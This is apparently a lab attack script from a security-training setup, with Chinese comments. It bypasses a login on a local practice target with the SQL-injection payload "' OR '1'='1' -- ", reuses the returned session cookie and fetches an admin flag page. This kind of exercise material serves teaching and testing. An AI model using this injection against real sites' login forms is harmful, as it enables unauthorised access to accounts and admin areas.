"""真实攻击验证：用 SQL 注入拿到的 session cookie 访问后台 /admin/flag，
从本地靶机（127.0.0.1:8081）真实返回内容中读取 flag，不发起任何公网请求。
靶机的启停由插件在选中场景时统一负责，这里是纯粹的攻击逻辑，不掺杂拉起
靶机这类环境准备工作。"""
import http.client
import sys
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "targets"))
import common  # noqa: E402

HOST = common.HOST
PORT = 8081


def login_and_get_cookie(conn: http.client.HTTPConnection) -> str | None:
    payload = {"username": "' OR '1'='1' -- ", "password": "anything"}
    body = urllib.parse.urlencode(payload)
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    conn.request("POST", "/login", body=body, headers=headers)
    resp = conn.getresponse()
    resp.read()
    return resp.getheader("Set-Cookie")


def main():
    conn = http.client.HTTPConnection(HOST, PORT, timeout=3)
    set_cookie = login_and_get_cookie(conn)
    if not set_cookie:
        print("[-] 登录绕过失败，无法获取会话")
        return
    cookie = set_cookie.split(";")[0]

    print(f"[*] GET http://{HOST}:{PORT}/admin/flag  Cookie: {cookie}")
    conn.request("GET", "/admin/flag", headers={"Cookie": cookie})
    resp = conn.getresponse()
    content = resp.read().decode()
    conn.close()

    print(f"[mock->real] HTTP {resp.status}")
    if resp.status == 200:
        print(f"[+] 页面内容: {content}")
    else:
        print(f"[-] 访问失败: {content}")


if __name__ == "__main__":
    main()
